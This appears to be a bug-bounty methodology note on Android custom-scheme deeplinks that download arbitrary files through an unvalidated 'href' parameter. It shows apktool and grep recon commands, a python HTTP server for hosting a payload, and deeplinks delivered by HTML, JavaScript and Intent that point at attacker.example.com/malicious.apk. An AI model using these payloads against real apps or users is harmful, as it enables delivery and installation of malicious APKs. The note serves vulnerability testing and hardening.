# Android Deeplink Arbitrary File Download via Unvalidated `href` Parameter

## Overview

Android apps exposing custom URI scheme deeplink handlers (e.g., `targetapp://video/`) sometimes accept arbitrary URLs via query parameters without validating file type or source domain. Victim opening crafted deeplink → target app fetches and downloads attacker-controlled file. If file manager installed, downloaded APKs may be launched with minimal additional user interaction.

## Indicators

- App registers custom URI scheme with deeplink intent filters
- Deeplink handler accepts URL-bearing query parameter (`href`, `url`, `link`, `redirect`) and fetches remote resource
- No domain allowlist or file-extension validation
- Downloaded content written to external/shared storage accessible to file manager
- No MIME type checking

## Exploitation

1. Decompile and inspect manifest:

```bash
apktool d target.apk -o target_decompiled
grep -r "targetapp://" target_decompiled/AndroidManifest.xml
grep -n "android:scheme" target_decompiled/AndroidManifest.xml
```

2. Identify URL-accepting parameters:

```bash
grep -rn "href" target_decompiled/smali/ --include="*.smali"
grep -rn "getQueryParameter" target_decompiled/sources/ --include="*.java"
```

3. Host payload:

```bash
python3 -m http.server 8080
```

4. Craft deeplink:

```
targetapp://video/?href=https://attacker.example.com/malicious.apk
```

5. Deliver via HTML anchor, JavaScript redirect, SMS, or Android Intent.

## HTTP Examples

### HTML delivery

```html
<a href="targetapp://video/?href=https://attacker.example.com/malicious.apk">Watch Video</a>
```

### JS redirect

```html
<script>window.location = "targetapp://video/?href=https://attacker.example.com/malicious.apk";</script>
```

### Android Intent

```java
Intent intent = new Intent(Intent.ACTION_VIEW);
intent.setData(Uri.parse("targetapp://video/?href=https://attacker.example.com/malicious.apk"));
startActivity(intent);
```

### Server-side request (attacker access log)

```
GET /malicious.apk HTTP/1.1
User-Agent: Dalvik/2.1.0 (Linux; U; Android 10; <device model>)
```

## Validation

### CONFIRM

1. Host benign text file at `https://attacker.example.com/test.txt`
2. Craft deeplink: `targetapp://video/?href=https://attacker.example.com/test.txt`
3. Open on test device
4. Observe HTTP request in server logs — confirms arbitrary URL fetch

### EXPLOIT

1. Replace with `test.apk` (benign APK)
2. Confirm app downloads without rejecting non-video MIME type

### POC

1. Ensure test device has file manager
2. Deliver APK deeplink
3. Observe whether file manager surfaces "Install" prompt
4. Document chain: deeplink → app download → file manager prompt → install dialog

## Key Takeaways

- Deeplink handlers built for in-app navigation then extended to accept external URLs without web-convention sanitization.
- Where to look: `AndroidManifest.xml` intent filters for custom schemes; smali/Java for `getQueryParameter("href")`, `getQueryParameter("url")`; handlers labelled `video`, `media`, `open`, `redirect` are high-value.
- Severity: P3 arbitrary file download → P2 near-RCE when file manager present.
- Variations: same pattern with `url`, `link`, `redirect`, `source`, `path` parameter names.
